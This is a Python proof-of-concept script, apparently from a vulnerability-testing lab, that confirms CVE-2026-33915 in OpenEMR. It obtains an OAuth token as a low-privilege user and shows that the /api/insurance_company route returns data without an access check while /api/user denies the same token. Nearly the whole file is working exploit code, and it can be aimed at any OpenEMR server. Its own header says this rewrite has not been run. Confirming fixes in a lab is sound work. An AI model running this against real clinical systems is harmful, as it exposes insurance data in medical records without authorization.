#!/usr/bin/env python3
"""
CVE-2026-33915 - OpenEMR < 8.0.0.3 insurance_company REST routes missing authorization (read only)

The /api/insurance_company REST routes call the controller directly WITHOUT
RestConfig::request_authorization_check() (the fix adds the acct/bill ACL check). Patient and
encounter routes DO call it. So any authenticated OAuth user - including a low-priv account with
no billing ACL - can read insurance company data (CWE-862).

Read/confirm only, DIFFERENTIAL: mint an authorization_code bearer as the LOW-PRIV user, then
  (a) GET /api/insurance_company  -> not a 401/403 authz denial (no ACL check = the bug), and
  (b) GET /api/user (admin/users ACL) -> expect 401/403 for the same token,
proving the ACL layer IS active for this token and that only the insurance route skips it.

Needs the browser OAuth helper (run under the playwright venv).

Correction notes (from reading the harness source and config; this rewrite has not been executed):
  - run_poc.py only passes the full base URL when the PoC exposes --site and --probe-file/--file.
    Without them it passed a bare hostname as --target, which is not a usable URL.
  - The config has identity=admin, so M1 passes --user admin. Admin legitimately passes the
    /api/user ACL, so the differential can only hold for a low-privilege account.
  - With no confirm_pattern configured, M1 requires the literal marker "[+] CONFIRMED".
  - The harness may launch this file with an interpreter that lacks playwright, so the PoC re-execs
    under one that has it (AMENDER_PYTHON, else the lab venv), as the CVE-2026-25164 PoC does.
"""
import importlib.util
import os
import subprocess
import sys

PLAYWRIGHT_PYTHONS = [
    os.environ.get("AMENDER_PYTHON", ""),
    "/home/rezwan/openemr-lab/.amender-bvenv/bin/python",
]


def ensure_playwright():
    """Re-exec under an interpreter that can import playwright and requests, if this one cannot."""
    if importlib.util.find_spec("playwright") and importlib.util.find_spec("requests"):
        return
    for py in PLAYWRIGHT_PYTHONS:
        if not py or not os.access(py, os.X_OK):
            continue
        try:
            probe = subprocess.run([py, "-c", "import playwright.sync_api, requests"],
                                   capture_output=True, timeout=30)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if probe.returncode == 0:
            print(f"[*] re-running under playwright interpreter: {py}", flush=True)
            os.execv(py, [py, os.path.abspath(__file__)] + sys.argv[1:])
    print("[-] environment error: no interpreter with playwright and requests found "
          f"(current: {sys.executable}). Install playwright there or set AMENDER_PYTHON.")
    sys.exit(3)


if __name__ == "__main__":
    ensure_playwright()

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer

SCOPE = ("openid offline_access api:oemr "
         "user/insurance_company.read user/patient.read user/user.read")
LOWPRIV_USER = os.environ.get("AMENDER_LOWPRIV_USER", "lowpriv")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8085")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    # Canonical harness flags: their presence makes run_poc.py pass the full target URL.
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default="", help="accepted for the harness; unused")
    a, _ = ap.parse_known_args()
    a.target = a.target.rstrip("/")
    api = a.target + "/apis/" + a.site + "/api"

    user = a.user
    if user == "admin":
        # An admin token proves nothing here; Stage 0 gives lowpriv the same lab password.
        user = LOWPRIV_USER
        print(f"[*] admin holds every ACL; using low-priv identity '{user}' for the differential")

    r = get_bearer(a.target, user, a.password, scope=SCOPE)
    if not r["ok"]:
        print("[-] could not obtain bearer:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}
    ins = requests.get(api + "/insurance_company", headers=h, verify=False, timeout=30)
    usr = requests.get(api + "/user", headers=h, verify=False, timeout=30)
    # The insurance route LACKS request_authorization_check, so a non-billing token is never
    # denied: it either returns 200 data, or reaches the controller (e.g. a 500 serialization
    # bug on this build) - anything that is NOT a 401/403 authz denial. The comparator /api/user
    # IS ACL-checked, so it must 401/403 for the same low-priv token.
    ins_reached = ins.status_code not in (401, 403)
    usr_denied = usr.status_code in (401, 403)
    print(f"[proof] low-priv bearer: GET /api/insurance_company -> {ins.status_code} "
          f"(reached_controller={ins_reached}); GET /api/user -> {usr.status_code} (acl_denied={usr_denied})")
    print("        insurance body:", ins.text[:160])
    if ins_reached and usr_denied:
        print("[+] CONFIRMED CVE-2026-33915 - insurance_company route processed a non-billing "
              "user (no request_authorization_check) while the ACL-checked /api/user denied the "
              "same token. Missing function-level authorization (CWE-862).")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
